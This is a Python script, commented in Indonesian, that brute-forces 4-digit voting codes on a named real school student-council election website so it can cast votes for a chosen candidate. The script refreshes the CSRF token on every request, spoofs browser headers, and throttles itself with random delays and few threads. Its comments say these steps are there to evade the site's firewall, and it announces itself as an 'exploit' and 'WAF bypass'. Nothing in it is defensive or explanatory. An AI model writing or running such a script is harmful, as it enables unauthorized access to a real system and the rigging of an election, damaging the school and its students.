import requests
from bs4 import BeautifulSoup
import time
import random
import threading

# ================= KONFIGURASI =================
BASE_URL = "https://pilketos.smpn16palembang.sch.id/"
TARGET_CALON = "01" # Ganti ke "02" atau "03" jika perlu
THREADS = 3         # Kurangi thread agar tidak dicurigai WAF
# ===============================================

# Header emulasi Chrome asli
HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Referer': BASE_URL,
    'Origin': 'https://pilketos.smpn16palembang.sch.id',
    'Connection': 'keep-alive',
    'Upgrade-Insecure-Requests': '1',
    'Sec-Fetch-Dest': 'document',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-Site': 'same-origin',
    'Sec-Fetch-User': '?1'
}

stop_event = threading.Event()

def get_new_session_and_token():
    """Membuat sesi baru dan mengambil token CSRF terbaru"""
    session = requests.Session()
    session.headers.update(HEADERS)
    try:
        res = session.get(BASE_URL, timeout=10)
        soup = BeautifulSoup(res.text, 'html.parser')
        token_input = soup.find('input', {'name': 'csrf_test_name'})
        if token_input:
            return session, token_input.get('value')
    except Exception as e:
        pass
    return session, None

def check_vote(kode_formatted, raw_kode):
    if stop_event.is_set(): return

    # Jeda acak 0.5 - 1.5 detik
    time.sleep(random.uniform(0.5, 1.5))
    
    # KARENA TOKEN CODEIGNITER SELALU BERUBAH, KITA AMBIL TOKEN BARU SETIAP REQUEST
    session, token = get_new_session_and_token()
    if not token:
        return

    data = {
        'csrf_test_name': token,
        'pil': TARGET_CALON,
        'kode': raw_kode # Kirim sebagai string (misal "1", "01", "001", "0001")
    }
    
    try:
        res = session.post(BASE_URL, data=data, timeout=10, allow_redirects=False)
        
        # 1. Jika Sukses (Redirect 302 / 303)
        if res.status_code in [301, 302, 303, 307]:
            print(f"\n[!!!] KODE DITEMUKAN: {kode_formatted} (Raw: {raw_kode}) - Server Redirect!")
            stop_event.set()
            return True
            
        # 2. Jika ada keyword sukses
        res_lower = res.text.lower()
        if "berhasil" in res_lower or "sukses" in res_lower or "terima kasih" in res_lower:
            print(f"\n[!!!] KODE DITEMUKAN: {kode_formatted} (Raw: {raw_kode}) - Pesan Sukses!")
            stop_event.set()
            return True
            
        # 3. Jika masih 403, berarti WAF memblokir kita
        if res.status_code == 403:
            print(f"[-] WAF memblokir request di kode {kode_formatted}. Menunggu 5 detik...")
            time.sleep(5)

    except Exception as e:
        pass

    return False

def brute(start, end):
    for i in range(start, end):
        if stop_event.is_set(): break
        
        # Uji dengan format 4 digit (0001)
        kode_padded = str(i).zfill(4)
        # Uji juga dengan format tanpa 0 di depan (1, 10, 100)
        kode_raw = str(i)
        
        # Kita coba kirim tanpa padding dulu (karena sistem mungkin tidak pakai 0)
        if check_vote(kode_raw, kode_raw):
            break
        
        # Jika tidak berhasil, coba yang ada 0-nya
        if check_vote(kode_padded, kode_padded):
            break

if __name__ == "__main__":
    print(f"=== EXPLOIT V5: ANTI-403 WAF BYPASS (Target: {TARGET_CALON}) ===")
    print("[*] Mode: Rotasi Sesi (Ambil Token Baru Tiap Request)")
    
    print("[*] Memulai brute force...")
    
    # Bagi rentang 0000-9999
    chunk = 10000 // THREADS
    threads = []
    for i in range(THREADS):
        t = threading.Thread(target=brute, args=(i*chunk, (i+1)*chunk if i < THREADS-1 else 10000))
        threads.append(t)
        t.start()
        
    for t in threads: t.join()
    
    if not stop_event.is_set():
        print("\n[-] Selesai. Kode tidak ditemukan. (Coba cek manual apakah IP kamu di-ban sementara oleh WAF)")
